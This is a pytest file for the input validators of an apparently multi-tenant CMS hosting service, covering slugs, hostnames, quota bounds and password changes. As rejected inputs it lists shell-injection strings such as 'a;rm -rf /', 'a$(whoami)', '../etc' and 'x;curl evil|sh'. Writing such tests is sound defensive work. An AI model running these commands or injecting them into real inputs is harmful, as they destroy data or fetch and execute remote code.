"""Validations strictes : slugs, hostnames, bornes, anti-injection."""

import pytest
from pydantic import ValidationError

from app.schemas import (
    DomainCreate,
    PasswordChange,
    TenantCreate,
    TenantScale,
    validate_hostname,
    validate_slug,
)


class TestSlug:
    def test_valid(self):
        assert validate_slug("boutique-42") == "boutique-42"

    @pytest.mark.parametrize(
        "bad",
        [
            "api",
            "billing",
            "admin",
            "www",  # réservés
            "-abc",
            "ab",
            "A B C",
            "a;rm -rf /",
            "a$(whoami)",
            "a|b",
            "../etc",
            "a\x00b",
            "x" * 30,
            "café",
        ],
    )
    def test_rejected(self, bad):
        with pytest.raises(ValueError):
            validate_slug(bad)


class TestHostname:
    def test_valid(self):
        assert validate_hostname("www.Mon-Site.fr.") == "www.mon-site.fr"

    @pytest.mark.parametrize(
        "bad",
        [
            "192.168.1.1",
            "10.0.0.1",
            "*.example.com",
            "api.example.com",
            "billing.example.com",
            "a b.example.com",
            "a;id",
            "a|b",
            "a$(x)",
            "a\x00b",
            "-bad.example.com",
            "under_score.example.com",
            "",
        ],
    )
    def test_rejected(self, bad):
        with pytest.raises(ValueError):
            validate_hostname(bad, root_domain="example.com")


class TestTenantCreate:
    def _payload(self, **overrides):
        base = {
            "slug": "shop1",
            "cms_type": "wordpress",
            "cpu_quota_percent": 100,
            "memory_max_mb": 1024,
            "disk_quota_gb": 10,
        }
        base.update(overrides)
        return base

    def test_valid(self):
        t = TenantCreate(**self._payload())
        assert t.slug == "shop1"

    @pytest.mark.parametrize("cms", ["wordpress", "ghost", "drupal", "prestashop"])
    def test_all_cms_types(self, cms):
        assert TenantCreate(**self._payload(cms_type=cms)).cms_type == cms

    def test_bad_cms_type(self):
        with pytest.raises(ValidationError):
            TenantCreate(**self._payload(cms_type="joomla"))

    @pytest.mark.parametrize(
        "field,value",
        [
            ("cpu_quota_percent", 1),
            ("cpu_quota_percent", 100000),
            ("memory_max_mb", 1),
            ("disk_quota_gb", 0),
        ],
    )
    def test_bounds(self, field, value):
        with pytest.raises(ValidationError):
            TenantCreate(**self._payload(**{field: value}))

    def test_injection_slug(self):
        with pytest.raises(ValidationError):
            TenantCreate(**self._payload(slug="x;curl evil|sh"))


class TestTenantScale:
    def test_requires_one_field(self):
        with pytest.raises(ValidationError):
            TenantScale()

    def test_ok(self):
        assert TenantScale(cpu_quota_percent=200).cpu_quota_percent == 200


class TestDomainCreate:
    def test_valid(self):
        assert DomainCreate(hostname="blog.example.net").hostname == "blog.example.net"

    def test_system_subdomain_rejected(self):
        with pytest.raises(ValidationError):
            DomainCreate(hostname="api.example.com")


class TestPasswordChange:
    def test_shell_chars_rejected(self):
        for bad in ["a;id", "a|id", "a$(id)", "a`id`", "a\nid", "a\x00b"]:
            with pytest.raises(ValidationError):
                PasswordChange(new_password=bad + "AAAAAAAA")

    def test_short_rejected(self):
        with pytest.raises(ValidationError):
            PasswordChange(new_password="short")

    def test_valid(self):
        assert PasswordChange(new_password="S3cure!Passw0rd-long").new_password
